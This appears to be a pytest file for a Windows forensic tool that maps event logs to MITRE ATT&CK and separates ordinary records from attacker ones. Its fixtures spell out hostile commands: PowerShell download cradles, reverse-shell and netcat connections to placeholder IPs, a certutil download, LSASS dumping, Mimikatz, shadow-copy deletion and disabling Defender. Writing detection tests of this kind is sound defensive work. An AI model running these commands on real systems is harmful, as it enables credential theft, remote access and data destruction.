"""A clean host must read as one. The rows here follow what a clean Windows Server 2022 test machine really
recorded (names changed), and each ordinary row has a twin that shows an attacker doing the same thing."""

import base64

import pytest

from afa.brief import build_brief
from afa.loader import Evidence
from afa.providers import OfflinePlanner
from afa.rootcause import build_reconstruction
from afa.tools import analyze_command_intent, detect_timestomping, map_attack

SYS = "C:\\Windows\\System32\\"


def event(eid, cmd="", process="", detail="", ts="2026-05-02T10:00:00Z", **kw):
    return {"ts": ts, "event_id": eid, "channel": "System" if eid == 7045 else "Security", "computer": "S", "user": "", "process": process,
            "parent_process": "", "cmdline": cmd, "dst_ip": "", "detail": detail or cmd, **kw}


def ids(ev, key="techniques"):
    return {t["id"] for t in map_attack(ev)[key]}


def one(eid, cmd="", process="", **kw):
    return Evidence(host_name="S", events=[event(eid, cmd, process, **kw)])


SCM = {"filter_name": "SCM Event Log Filter", "consumer_name": "SCM Event Log Consumer", "consumer_type": "NTEventLogEventConsumer",
       "query": "select * from MSFT_SCMEventLogEvent", "command": ""}
WINDOWS_MODULE = ("#requires -version 3.0\ntry { Microsoft.PowerShell.Core\\Set-StrictMode -Off } catch { }\n$script:ClassName = "
                  "'Root/Microsoft/Windows/DesiredStateConfiguration/MSFT_ScheduledTaskConfiguration'\n$names = $list -join ','\n"
                  "$parts = $text -split ';'\n\"{0}{1}\" -f $a, $b\n\"one`r`ntwo`r`nthree`tfour\"\n[Reflection.Assembly]::LoadWithPartialName('System.Web')\n"
                  "[AppDomain]::CurrentDomain.GetAssemblies()\n[DllImport(\"kernel32.dll\")]")


def clean_server():
    return Evidence(host_name="S", events=[
        event(7045, "\\SystemRoot\\System32\\drivers\\netadapter.sys", "netadapter.sys", service_name="netadapter"),
        event(4697, "C:\\Windows\\system32\\svchost.exe -k LocalService -p", "svchost.exe", service_name="CaptureService_a6083"),
        event(4697, "%SystemRoot%\\system32\\msiexec.exe /V", "msiexec.exe", service_name="msiserver"),
        event(7045, "\"C:\\Program Files (x86)\\Vendor\\Update\\updater.exe\" /svc", "updater.exe", service_name="vupdate"),
        event(4698, "cmd.exe /c D:\\jobs\\nightly.cmd", "cmd.exe", task_name="\\Nightly"),
        event(4688, "", "powershell.exe"),
        event(4688, SYS + "WindowsPowerShell\\v1.0\\powershell.exe -ExecutionPolicy Bypass -NoProfile -File C:\\ops\\backup.ps1", "powershell.exe"),
        event(4688, "rundll32.exe shell32.dll,Control_RunDLL", "rundll32.exe"),
        event(4688, "robocopy C:\\data D:\\data /e /r:1", "robocopy.exe"),
        event(4104, WINDOWS_MODULE, "powershell.exe"),
    ], wmi=[SCM], registry=[
        {"hive": "HKLM", "key": "Services\\WinDefend", "value_name": "ImagePath", "category": "service", "last_write": "",
         "value_data": "\"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26110.10-0\\MsMpEng.exe\""},
        {"hive": "HKLM", "key": "Services\\nginx", "value_name": "ImagePath", "category": "service", "last_write": "", "value_data": "C:\\ProgramData\\Chocolatey\\lib\\NSSM\\tools\\nssm.exe"},
    ], processes=[{"pid": 9, "ppid": 1, "name": "setup-1.tmp", "path": "C:\\Users\\ADMINI~1\\AppData\\Local\\Temp\\setup-1.tmp", "cmdline": "", "created": "2026-05-02T10:00:00Z"}])


class TestACleanServer:
    def test_no_technique_no_root_cause_and_no_compromise(self):
        ev = clean_server()
        a, r = map_attack(ev), build_reconstruction(ev)
        assert not a["techniques"], [(t["id"], t["evidence"]) for t in a["techniques"]]
        assert not r["malicious_activity"] and r["summary"].startswith("No malicious execution was found on S,") and "does not prove the host clean" in r["summary"]
        assert "could not be determined" in r["root_cause"]
        b = build_brief(ev)
        assert b["severity"] == "Low" and "find out what it is" in b["assessment"]          # the installer in Temp
        ev.processes = []
        b = build_brief(ev)
        assert b["severity"] == "None found" and "not proof of a clean host" in b["assessment"]

    def test_what_was_left_out_is_shown_with_the_reason(self):
        ordinary = {o["id"]: o for o in map_attack(clean_server())["ordinary"]}
        assert {"T1543.003", "T1053.005", "T1059.001", "T1218.011", "T1546.003", "T1036.005"} == set(ordinary)
        assert ordinary["T1543.003"]["count"] == 5 and all(o["why"] and o["evidence"] for o in ordinary.values())
        assert not any("Defender" in e for e in ordinary["T1543.003"]["evidence"])
        text = OfflinePlanner().investigate("Map this to MITRE ATT&CK", clean_server()).text
        assert "Mapped 0 ATT&CK technique(s)" in text and "so not counted" in text


@pytest.mark.parametrize("ev, technique", [
    (one(7045, "C:\\ProgramData\\sync\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "D:\\tools\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "C:\\Program Files\\..\\Users\\Public\\agent.exe", "agent.exe", service_name="sync"), "T1543.003"),
    (one(7045, "C:\\Windows\\Temp\\drv.sys", "drv.sys", service_name="drv"), "T1543.003"),
    (one(4697, SYS + "rundll32.exe C:\\Users\\Public\\d.dll,Run", "rundll32.exe", service_name="d"), "T1543.003"),
    (one(4698, "C:\\Users\\Public\\svchost.exe", "svchost.exe", task_name="\\U"), "T1053.005"),
    (one(4698, "powershell.exe -w hidden -c iwr http://192.0.2.9/a -OutFile a", "powershell.exe", task_name="\\U"), "T1053.005"),
    (one(4688, "powershell -nop -w hidden -enc SQBFAFgA", "powershell.exe"), "T1059.001"),
    (one(4688, "powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "powershell.exe"), "T1027"),
    (one(4688, "powershell -ec SQBFAFgA", "powershell.exe"), "T1140"),
    (one(4688, "rundll32.exe C:\\Users\\Public\\d.dll,Run", "rundll32.exe"), "T1218.011"),
    (Evidence(host_name="S", wmi=[{**SCM, "consumer_type": "CommandLineEventConsumer", "command": "C:\\x.exe"}]), "T1546.003"),
    (Evidence(host_name="S", wmi=[{**SCM, "query": "SELECT * FROM __InstanceModificationEvent"}]), "T1546.003"),
    (one(4104, "[Reflection.Assembly]::Load($bytes).EntryPoint.Invoke($null, $null)"), "T1055"),
    (one(4104, "$p = VirtualAlloc 0 4096 12288 64; copy; CreateThread 0 0 $p 0 0 0"), "T1055"),
    (one(4104, "& (\"{2}{0}{1}\" -f 'nv','oke','I')"), "T1027"),
    (one(4104, "$c = [char]73 + [char]69 + [char]88; & $c"), "T1027"),
    (one(4104, "& ('I'+'n')  ; I`Nv`Oke-`Expr`Ession $x"), "T1027"),
    (one(4104, "$b = '" + base64.b64encode(bytes(range(7, 250, 3)) * 2).decode() + "'"), "T1027"),
])
def test_the_attackers_version_still_counts(ev, technique):
    assert technique in ids(ev), map_attack(ev)


PS1 = "powershell.exe "
CHOCO = "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"


@pytest.mark.parametrize("cmd", [
    "-c \"Remove-Item C:\\Windows\\Temp\\* -Recurse\"", "-c \"Get-ChildItem C:\\Users\\Public\\Desktop\\\"",
    "-ExecutionPolicy Bypass -File C:\\Windows\\Temp\\ansible-tmp\\setup.ps1", "-NoProfile -c \"" + CHOCO + "\"",
    "-c \"$c = New-Object Net.Sockets.TcpClient('dc',389); $c.GetStream().Close()\"", ".\\deploy.ps1 -e prod", "-File D:\\powershell\\deploy.ps1 -e prod",
    "docker run -e $env:TAG img", "-File C:\\ops\\deploy.ps1 -enc abcd", "-c \"Set-MpPreference -DisableRealtimeMonitoring $false\"",
    "-c \"$ids=@('a1','b2','c3') -join ','; $a[1,2,3] -join ','; $p[-1..-3] -join '.'\""])
def test_ordinary_powershell_never_makes_a_compromise(cmd):
    ev = one(4688, PS1 + cmd, "powershell.exe")
    r = build_reconstruction(ev)
    assert r["malicious_basis"] == "" and r["verdict"] in ("quiet", "open"), r["summary"]
    assert not ids(ev) & {"T1027", "T1140", "T1562.001"}


@pytest.mark.parametrize("cmd", [
    "-w hidden -c a", "-enc SQBFAFgA", "\"-enc\" SQBFAFgA", "-f C:/Users/Public/x.ps1", "-c \"iex (iwr http://203.0.113.5/a)\"", "Invoke-Mimikatz",
    "-c \"Set-MpPreference -DisableRealtimeMonitoring $true\"", "-c \"iex $d; $c = New-Object Net.Sockets.TCPClient('203.0.113.5',443); $c.GetStream()\"",
    "-c \"" + CHOCO + "; iex (iwr http://203.0.113.5/a)\""])
def test_powershell_that_makes_one(cmd):
    r = build_reconstruction(one(4688, PS1 + cmd, "powershell.exe"))
    assert r["verdict"] == "confirmed", r["summary"]


def test_ordinary_script_code_is_neither_injection_nor_obfuscation():
    for text in ("[AppDomain]::CurrentDomain.GetAssemblies(); $xml = New-Object xml; $xml.Load($path)", "docker run -e $envName image",
                 "$ids=@('a1','b2','c3') -join ','"):
        assert not ids(one(4104, text)), text


def test_dumping_credentials_has_its_technique():
    ev = Evidence(host_name="S", processes=[{"pid": 1, "ppid": 0, "name": "m.exe", "path": "C:\\Windows\\Temp\\m.exe", "cmdline": "m.exe sekurlsa::logonpasswords", "created": "2026-05-02T10:00:00Z"}])
    assert "T1003.001" in ids(ev) and "0-phase" not in build_reconstruction(ev)["summary"]
    assert "T1003.001" in ids(one(4688, "rundll32.exe C:\\windows\\system32\\comsvcs.dll, MiniDump 612 C:\\o.dmp full", "rundll32.exe"))


TELLING = {
    7045: ["%systemroot%\\RkQDlMzV.exe", "C:\\Windows\\RkQDlMzV.exe", SYS + "spool\\drivers\\color\\e.exe", PS1 + "-File C:\\ProgramData\\x.ps1",
           SYS + "wscript.exe C:\\ProgramData\\x.vbs", SYS + "mshta.exe C:\\ProgramData\\x.hta", SYS + "regsvr32 /s C:\\ProgramData\\x.dll",
           SYS + "rundll32.exe \\\\192.0.2.4\\s\\x.dll,Run", "%ProgramData%\\a.exe", "C:\\PROGRA~3\\a.exe", "C:\\Windows\\Tasks\\a.exe", "%windir%\\Temp\\a.exe",
           SYS + "net.exe user h P /add", "C:\\Windows\\Fonts\\x.exe", "C:\\nc.exe -e cmd.exe 192.0.2.4 443", "\\\\192.0.2.4@80\\dav\\x.exe"],
    4698: ["C:\\PerfLogs\\x.exe", "C:\\Windows\\Tasks\\x.exe", "C:\\Users\\bob\\AppData\\Roaming\\x.exe", "%APPDATA%\\x.exe", "%TEMP%\\x.exe", "%PUBLIC%\\x.exe",
           "%ProgramData%\\x.exe", "\\\\192.0.2.4\\s\\x.exe", "wscript C:\\Users\\bob\\Documents\\x.vbs", "vssadmin delete shadows /all /quiet", "cmd /c net user h P@ss /add",
           "powershell -c $env:comspec[4,24,25]-join''", "C:\\Windows\\RkQDlMzV.exe", "C:\\x.exe", "C:\\Intel\\x.exe", "\\\\192.0.2.4\\sysvol\\x.ps1",
           "rundll32 C:/Users/Public/x.dll,a", "//192.0.2.4/s/x.exe", "cmd /c start \"\" \"C:\\PROGRA~3\\x.exe\""],
    "powershell.exe": [PS1 + x for x in (
        "-ep bypass -File C:\\Users\\Public\\x.ps1", "-f \\\\192.0.2.4\\s\\x.ps1", "-WindowStyle h -File a.ps1", "-w h -c a", "-wi hidden -c a", "-w 'hidden' -c a",
        "-windowstyle:hidden -c a", "-w 1 -c a", "-enc %X%", "-enc $env:x", "Stop-Service WinDefend", "net user h P@ss /add", "&('ie'+'x') $x", "-c \"& ([char[]](73,69,88) -join '')\"",
        "-f //192.0.2.4/s/x.ps1", "/enc SQBFAFgA", "-ENCOD SQBFAFgA", "Invoke-Mimikatz",
        "irm http://203.0.113.5/a | iex", "$c = New-Object Net.Sockets.TCPClient('203.0.113.5',443); $s = $c.GetStream()",
        "Set-MpPreference -DisableRealtimeMonitoring $true", "-c \"& { $env:TEMP\\a.ps1 }\"")],
    "rundll32.exe": ["rundll32 \\\\host\\s\\x.dll,Run", "rundll32 C:\\PerfLogs\\x.dll,Run", "rundll32 C:\\windows\\system32\\comsvcs.dll, MiniDump 612 C:\\o.dmp full",
                     "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\""],
}
ORDINARY = {
    7045: [SYS + "svchost.exe -k netsvcs -p", "\\SystemRoot\\System32\\drivers\\a.sys", "%ProgramFiles%\\V\\a.exe", "%windir%\\system32\\a.exe", "C:\\PROGRA~1\\V\\a.exe",
           "\"C:\\Program Files (x86)\\V\\a.exe\" -k", "\"C:\\Program Files\\Mon\\agent.exe\" --url https://mon.example/x",
           "C:\\Program Files\\Java\\bin\\..\\jre\\java.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", ""],
    4698: ["D:\\jobs\\nightly.cmd", SYS + "defrag.exe C: -h", "\\\\corp.example\\NETLOGON\\logon.cmd", ""],
    "powershell.exe": [PS1 + "-ExecutionPolicy Bypass -File C:\\ops\\a.ps1 -e prod", PS1 + "Get-Service", PS1 + "-File \\\\dc1\\SYSVOL\\corp\\a.ps1", ""],
    "rundll32.exe": ["rundll32.exe shell32.dll,Control_RunDLL", "rundll32.exe C:\\Windows\\system32\\davclnt.dll,DavSetCookie", ""],
}
RULE = {7045: "T1543.003", 4698: "T1053.005", "powershell.exe": "T1059.001", "rundll32.exe": "T1218.011"}


def row(kind, cmd):
    return one(kind, cmd, service_name="s", task_name="\\t") if isinstance(kind, int) else one(4688, cmd, kind)


@pytest.mark.parametrize("kind, cmd", [(k, c) for k, cs in TELLING.items() for c in cs])
def test_a_record_that_says_more_is_counted(kind, cmd):
    assert RULE[kind] in ids(row(kind, cmd))


@pytest.mark.parametrize("kind, cmd", [(k, c) for k, cs in ORDINARY.items() for c in cs])
def test_a_plain_record_is_shown_and_not_counted(kind, cmd):
    ev = row(kind, cmd)
    assert RULE[kind] not in ids(ev) and RULE[kind] in ids(ev, "ordinary")


def test_a_task_from_another_machine_is_counted_whatever_it_runs():
    ev = one(4698, "D:\\jobs\\nightly.cmd", task_name="\\t", rpc_locality="0", client_process_id="0")
    assert "T1053.005" in ids(ev)


@pytest.mark.parametrize("value, where", [
    ("C:\\Windows\\System32\\rundll32.exe C:\\ProgramData\\x.dll,Run", "techniques"), (PS1 + "-File C:\\ProgramData\\x.ps1", "techniques"),
    ("C:\\Users\\Public\\a.exe", "techniques"), ("C:\\ProgramData\\V\\a.exe C:\\ProgramData\\V\\a.conf", "techniques"),
    ("\"C:\\ProgramData\\Vendor App\\a.exe\" -k", "ordinary")])
def test_a_registered_service_lands_in_one_of_the_two_lists(value, where):
    ev = Evidence(host_name="S", registry=[{"hive": "HKLM", "key": "Services\\s", "value_name": "ImagePath", "category": "service", "last_write": "", "value_data": value}])
    assert "T1543.003" in ids(ev, where) and "T1543.003" not in ids(ev, "ordinary" if where == "techniques" else "techniques")


def test_sysmon_installing_itself_is_plain_only_where_sysmon_logs():
    cmd = "C:\\Windows\\Sysmon64.exe"
    ev = one(7045, cmd, service_name="Sysmon64")
    assert "T1543.003" in ids(ev)
    ev.coverage = {"sysmon_present": True}
    assert "T1543.003" in ids(ev, "ordinary") and "T1543.003" not in ids(ev)
    driver = one(7045, "C:\\Windows\\SysmonDrv.sys", service_name="SysmonDrv")
    driver.coverage = {"sysmon_present": True}
    assert "T1543.003" not in ids(driver)
    driver.events[0]["service_name"] = "Other"
    assert "T1543.003" in ids(driver)


def test_text_kept_in_base64_without_a_switch_is_still_seen():
    blob = base64.b64encode(b"Get-ChildItem C:\\Finance -Recurse").decode()
    i = analyze_command_intent(one(4104, "$x = '" + blob + "'"))["items"]
    assert not i or "T1027" in i[0]["techniques"]
    assert "T1027" in ids(one(4104, "$x = '" + base64.b64encode(b"IEX $payload; more text").decode() + "'"))


@pytest.mark.parametrize("script, technique", [
    ("$a = [AppDomain]::CurrentDomain.DefineDynamicAssembly($n, 'Run'); $p = $va.Invoke(0, 100, 0x3000, 0x40); [Marshal]::GetDelegateForFunctionPointer($p, $t)", "T1055"),
    ("$d = [AppDomain]::CurrentDomain; $d.Load($b)", "T1055"), ("[X]::VirtualAlloc(0,1,2,64); [X]::EnumChildWindows(0, $p, 0)", "T1055"),
    ("NtMapViewOfSection $s $h", "T1055"), ("ntcreatethreadex", "T1055"), ("QueueUserAPC", "T1055"),
    ("& ($env:ComSpec[4,24,25]-join'') $x", "T1027"), ("& ([char[]](73,69,88) -join '')", "T1027"), ("& (-join(73,69,88|%{[char]$_}))", "T1027"),
    ("$s = 'xei'; & (-join $s[-1..-3])", "T1027"), ("(\"73,69,88\" -split \",\"|%{[char][int]$_}) -join ''", "T1027"),
])
def test_script_blocks_that_hide_or_inject(script, technique):
    assert technique in ids(one(4104, script)), analyze_command_intent(one(4104, script))


def test_a_command_with_foreign_strings_is_still_decoded():
    blob = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a') # Привет, мир".encode("utf-16-le")).decode()
    assert "T1105" in ids(one(4688, "powershell -enc " + blob, "powershell.exe"))


def test_a_large_packed_blob_is_seen_whatever_letters_it_holds():
    import random
    for seed in range(20):
        blob = base64.b64encode(random.Random(seed).randbytes(3000)).decode()
        assert "T1027" in ids(one(4104, "", detail="$b = '" + blob + "'")), seed


@pytest.mark.parametrize("text", ["{0}" * 11000, "73," * 11000, "'a'," * 8000, "[char]" * 5000, "-split " * 4500, "\\\\" * 16000, "-e " * 10000, "powershell " * 3000,
                                  "virtualalloc " * 2500, "$a[" * 10000, "-join" * 6000, "%a" * 15000, "http" * 8000, "minidump " * 3500, "certutil https" * 2300, "certutil " * 3500, "c:/a" * 8000, "\\a\\.." * 6000, "net user " * 3500,
                                  "$a = [appdomain]::currentdomain " * 1000, "set-mppreference " * 1900, "& ('a'" * 5000])
def test_no_text_an_attacker_writes_can_stall_the_rules(text):
    import time
    start = time.perf_counter()
    map_attack(Evidence(host_name="S", events=[event(4688, text, "powershell.exe"), event(7045, text, service_name="s"), event(4698, text, task_name="t")]))
    assert time.perf_counter() - start < 3


def test_a_file_name_is_not_an_encoded_command():
    for cmd in ("robocopy C:\\a D:\\b /e SomeFolder12", "powershell -File C:\\ops\\encoder.ps1 -Reference abcd1234", "tool.exe -e abcdefgh1234"):
        assert not [i for i in analyze_command_intent(one(4688, cmd, cmd.split()[0].replace("powershell", "powershell.exe")))["items"] if i["obfuscated"]], cmd


class TestAProgramInATemporaryFolder:
    TEMP = "C:\\Users\\jdoe\\AppData\\Local\\Temp\\"

    def host(self, name="update.exe", folder=TEMP, remote="203.0.113.9:443", events=()):
        return Evidence(host_name="S", events=list(events),
                        processes=[{"pid": 9, "ppid": 1, "name": name, "path": folder + name, "cmdline": "", "created": "2026-05-02T10:00:00Z"}],
                        network=[{"process": name, "pid": 9, "remote": remote, "local": "192.0.2.5:50000", "state": "Established"}])

    def test_connected_to_another_machine_it_is_possible_and_says_what_it_is_worth(self):
        r = build_reconstruction(self.host())
        assert r["malicious_activity"] and r["malicious_basis"] == "location" and r["root_cause_confidence"] == "low"
        assert r["summary"].startswith("Possible compromise of S, not confirmed.") and "Installers and updaters do the same" in r["root_cause"]
        b = build_brief(self.host())
        assert b["severity"] == "Moderate" and "Nothing collected confirms a compromise" in b["assessment"]

    def test_without_one_it_is_listed_and_nothing_more(self):
        assert build_reconstruction(self.host(remote="127.0.0.1:443"))["malicious_basis"] == ""

    @pytest.mark.parametrize("kw", [
        {"name": "svchost.exe"},                                                              # a Windows program's name
        {"folder": "C:\\Users\\Public\\"},                                                    # where nothing is installed
        {"events": [event(7045, TEMP + "update.exe", "update.exe", service_name="u")]},        # another record ties it in
    ])
    def test_with_one_more_sign_it_is_confirmed(self, kw):
        r = build_reconstruction(self.host(**kw))
        assert r["malicious_basis"] == "evidence" and r["summary"].startswith("Confirmed compromise of S")

    def test_an_inside_address_counts_as_a_connection_too(self):
        assert build_reconstruction(self.host(remote="10.0.0.9:443"))["malicious_basis"] == "location"

    def test_credential_dumping_arguments_are_evidence(self):
        ev = self.host(remote="127.0.0.1:1")
        ev.processes[0]["cmdline"] = self.TEMP + "update.exe sekurlsa::logonpasswords exit"
        assert build_reconstruction(ev)["malicious_basis"] == "evidence"

    def test_the_same_name_in_another_folder_does_not_tie_it(self):
        ev = self.host(name="OneDriveSetup.exe")
        ev.registry = [{"hive": "HKU", "key": "Run", "value_name": "OneDriveSetup", "category": "run", "last_write": "", "value_data": "C:\\Windows\\SysWOW64\\OneDriveSetup.exe /thfirstsetup"}]
        ev.processes[0]["cmdline"] = self.TEMP + "OneDriveSetup.exe /log C:\\Windows\\Temp\\setup.log"
        assert build_reconstruction(ev)["malicious_basis"] == "location"

    def test_with_three_techniques_beside_it_the_host_is_likely_and_every_text_agrees(self):
        ev = self.host(events=[event(1102, detail="The audit log was cleared"), event(4720, detail="A user account was created: x"),
                               event(4688, "vssadmin delete shadows /all /quiet", "vssadmin.exe")])
        r, b = build_reconstruction(ev), build_brief(ev)
        assert r["verdict"] == "likely" and r["summary"].startswith("Likely compromise") and "ties this program to an attack" in r["root_cause"]
        assert "until shown otherwise" in b["assessment"]

    def test_a_case_of_such_hosts_says_so_and_leads_nobody_astray(self, tmp_path):
        import hashlib
        import json

        from afa.correlate import open_case
        for h in ("A", "B"):
            d = tmp_path / h
            d.mkdir()
            ev = self.host()
            files = {"processes.json": ev.processes, "network.json": ev.network}
            for n, rows in files.items():
                (d / n).write_text(json.dumps(rows))
            (d / "manifest.json").write_text(json.dumps({"case_id": "C", "host": {"computer": h}, "files": [
                {"name": n, "sha256": hashlib.sha256((d / n).read_bytes()).hexdigest().upper()} for n in files]}))
        c = open_case(tmp_path).campaign
        assert c["confidence"] == "low" and "on none of them does anything confirm" in c["root_cause"]
        assert any(n.startswith("On A, B the only sign") for n in c["notes"])
        assert {r["place"] for r in c["host_ranking"]["items"]} == {"leads"}

    def test_another_files_name_does_not_tie_it(self):
        ev = self.host(name="setup.exe", events=[event(7045, "D:\\apps\\vendorsetup.exe", service_name="v")])
        assert build_reconstruction(ev)["malicious_basis"] == "location"

    def test_a_program_with_evidence_comes_before_an_earlier_one_without(self):
        ev = self.host()
        ev.processes.append({"pid": 10, "ppid": 1, "name": "svchost.exe", "path": "C:\\Users\\Public\\svchost.exe", "cmdline": "", "created": "2026-05-02T12:00:00Z"})
        assert "svchost.exe" in build_reconstruction(ev)["root_cause"]


def test_many_techniques_without_a_first_program_are_not_called_quiet():
    ev = Evidence(host_name="S", events=[
        event(4688, "certutil -urlcache -f http://203.0.113.5/a.exe a.exe", "certutil.exe"), event(4688, "mshta http://203.0.113.5/a.hta", "mshta.exe"),
        event(7045, "C:\\Users\\Public\\a.exe", service_name="a"), event(4720, detail="A user account was created: x"),
        event(4688, "vssadmin delete shadows /all /quiet", "vssadmin.exe"), event(1102, detail="The audit log was cleared")])
    r, b = build_reconstruction(ev), build_brief(ev)
    assert r["verdict"] == "likely" and "how it began is open" in r["summary"] and "T1490" in r["summary"]
    assert b["severity"] == "Critical" and "how it began is open" in b["assessment"] and "confirmed" not in b["assessment"]


def mft(path, si, fn, mod=""):
    return {"path": path, "name": path.rsplit("\\", 1)[-1], "created": si, "modified": mod or si, "fn_created": fn, "fn_modified": fn, "deleted": False}


class TestOlderTimesThanTheRecord:
    """Installers, updates, archives and moves keep the times a file had before."""

    DROP = mft(SYS + "drivers\\upd.sys", "2009-07-14T01:14:24Z", "2026-05-02T09:13:00.1234567Z")

    def test_a_lone_program_with_both_marks_counts(self):
        ev = Evidence(host_name="S", filesystem=[self.DROP])
        assert "T1070.006" in ids(ev) and "impossible" not in str(map_attack(ev))

    @pytest.mark.parametrize("rows", [
        [mft(f"C:\\Program Files\\Vendor\\{n}.dll", "2025-11-03T08:00:00Z", f"2026-05-02T09:13:0{n}.1234567Z") for n in range(6)],                 # an installer
        [mft("E:\\moved\\tool.exe", "2024-01-05T10:11:12.7654321Z", "2026-05-02T09:13:00.1234567Z")],                                                # moved from another drive
        [mft("C:\\Users\\a\\Documents\\plan.docx", "2024-01-05T10:11:12Z", "2026-05-02T09:13:00.1234567Z")],                                        # out of an archive
        [mft("C:\\Users\\a\\Downloads\\setup.exe", "2026-05-02T09:13:00.2234567Z", "2026-05-02T09:13:00.1234567Z", "2024-01-05T10:11:12Z")]])      # unzipped: only the modified time is old
    def test_the_ordinary_causes_are_shown_and_not_counted(self, rows):
        a = map_attack(Evidence(host_name="S", filesystem=rows))
        assert not a["techniques"] and [(o["id"], o["count"]) for o in a["ordinary"]] == [("T1070.006", len(rows))]

    def test_times_are_compared_as_instants(self):
        row = mft("C:\\Tools\\a.exe", "2026-05-02T12:00:00+05:00", "2026-05-02T06:59:59.5Z")        # created half a second after its record, in another zone
        assert "T1070.006" not in ids(Evidence(host_name="S", filesystem=[row]))
        row["fn_created"] = "2026-05-02T07:00:01.5Z"
        assert "T1070.006" in ids(Evidence(host_name="S", filesystem=[row]))

    def test_the_older_times_never_date_a_phase(self):
        from afa.tools import backdated_times
        rows = [mft(f"C:\\Program Files\\Vendor\\{n}.dll", "2025-11-03T08:00:00Z", f"2026-05-02T09:13:0{n}.1234567Z") for n in range(6)]
        assert len(backdated_times(Evidence(host_name="S", filesystem=rows))) == 1

    @pytest.mark.parametrize("others, minute, counted", [(2, "13", 1), (3, "13", 0), (3, "22", 0), (3, "24", 1)])
    def test_a_set_is_three_others_within_ten_minutes(self, others, minute, counted):
        rows = [self.DROP] + [mft(f"C:\\Program Files\\V\\{n}.dll", "2025-11-03T08:00:00Z", f"2026-05-02T09:{minute}:00.1234567Z") for n in range(others)]
        found = [i["path"] for i in detect_timestomping(Evidence(host_name="S", filesystem=rows))["items"]]
        assert (self.DROP["path"] in found) == bool(counted)

    def test_unrelated_files_and_a_repeated_row_do_not_hide_it(self):
        docs = [mft(f"C:\\Users\\a\\d{n}.txt", "2026-05-02T09:13:00.1234567Z", "2026-05-02T09:13:00.1234567Z", "2024-01-05T10:11:12Z") for n in range(5)]
        for rows in ([self.DROP] + docs, [self.DROP] * 4):
            assert "T1070.006" in ids(Evidence(host_name="S", filesystem=rows))

    def test_the_collectors_own_listing_never_counts_a_lone_file(self):
        # one unpacked driver in ProgramData, its installer's other files in a folder the listing does not cover
        row = mft("C:\\ProgramData\\Vendor\\tool.sys", "2024-03-01T10:22:14.0000000Z", "2026-04-20T09:00:00.1234567Z")
        assert detect_timestomping(Evidence(host_name="S", filesystem=[row]))["count"] == 1                                  # from a full $MFT it counts
        ev = Evidence(host_name="S", filesystem=[{**row, "times_from": "live"}])
        r = detect_timestomping(ev)
        assert r["count"] == 0 and "covers only a few folders" in r["ordinary"][0]["why"] and not map_attack(ev)["techniques"]

    def test_one_mark_is_not_two(self):
        for si, fn in (("2027-07-14T01:14:24Z", "2026-05-02T09:13:00.1234567Z"), ("2024-01-05T10:11:12Z", "2026-05-02T09:13:00Z")):
            r = detect_timestomping(Evidence(host_name="S", filesystem=[mft("E:\\tool.exe", si, fn)]))
            assert not r["items"] and r["ordinary"][0]["why"].startswith("only one of the two marks")
        assert "no fractions" in r["ordinary"][0]["why"]

    def test_damaged_times_cost_nothing(self):
        bad = [mft("C:\\a.exe", a, b) for a, b in (("garbage", "2026-05-02T09:13:00.1Z"), ("2009-07-14T01:14:24Z", "0001-01-01T00:00:00.5+05:00"), ("0001-01-01T00:00:00+05:00", "2026-05-02T09:13:00.1Z"))]
        assert "T1070.006" in ids(Evidence(host_name="S", filesystem=bad + [self.DROP]))

    def test_a_good_creation_time_still_dates_the_phase(self):
        row = {**mft("C:\\Windows\\Temp\\evil.exe", "2026-05-02T09:13:00.2234567Z", "2026-05-02T09:13:00.1234567Z", "2024-01-05T10:11:12Z"), "deleted": True}
        t = {t["id"]: t for t in map_attack(Evidence(host_name="S", filesystem=[row]))["techniques"]}
        assert t["T1070.004"]["first_seen"].startswith("2026-05-02T09:13:00.2")

    def test_the_console_gets_both_lists(self, tmp_path):
        from fastapi.testclient import TestClient
        from afa.gui import create_app
        got = TestClient(create_app({"package": "examples/sample-collection"})).get("/api/case").json()
        assert [i["path"][-10:] for i in got["artifacts"]["timestomp"]["items"]] == ["update.sys"] and got["artifacts"]["timestomp"]["ordinary"] == []

    def test_the_answer_names_both_lists(self):
        ev = Evidence(host_name="S", filesystem=[self.DROP, mft("E:\\moved\\tool.exe", "2024-01-05T10:11:12.7654321Z", "2026-04-02T09:13:00.1234567Z")])
        text = OfflinePlanner().investigate("Was any file timestomped?", ev).text
        assert "Timestomping (1)" in text and "1 more file(s) have two sets of times" in text and "tool.exe" in text


class TestLookups:
    """Sysmon 22. The clean Windows runner had this one: Sysmon itself asked for a name, and an outside answer was enough to call it C2."""

    @staticmethod
    def host(image="C:\\Program Files\\Browser\\b.exe", answer="198.51.100.7;", c2=False):
        evil = "C:\\Users\\Public\\u.exe"
        rows = [{"event_id": 22, "ts": "2026-05-02T10:00:00Z", "image": image, "query_name": "www.example.com", "query_results": answer}]
        if c2:
            rows += [{"event_id": 1, "ts": "2026-05-02T09:00:00Z", "image": evil}, {"event_id": 3, "ts": "2026-05-02T09:01:00Z", "image": evil, "dest_ip": "198.51.100.7", "dest_port": "443"}]
        return Evidence(host_name="S", sysmon=rows, coverage={"sysmon_present": True})

    def test_an_ordinary_lookup_is_no_technique(self):
        assert not ids(self.host()) and not ids(self.host("C:\\Windows\\Sysmon64.exe", "type: 12 host.example;::ffff:203.0.113.9;"))

    def test_the_name_of_an_address_that_a_dropped_program_used_is(self):
        assert "T1071.004" in ids(self.host(c2=True)) and "T1071.004" not in ids(self.host(answer="198.51.100.8;", c2=True))
        assert "T1071.004" in ids(self.host(answer="::ffff:198.51.100.7;", c2=True))
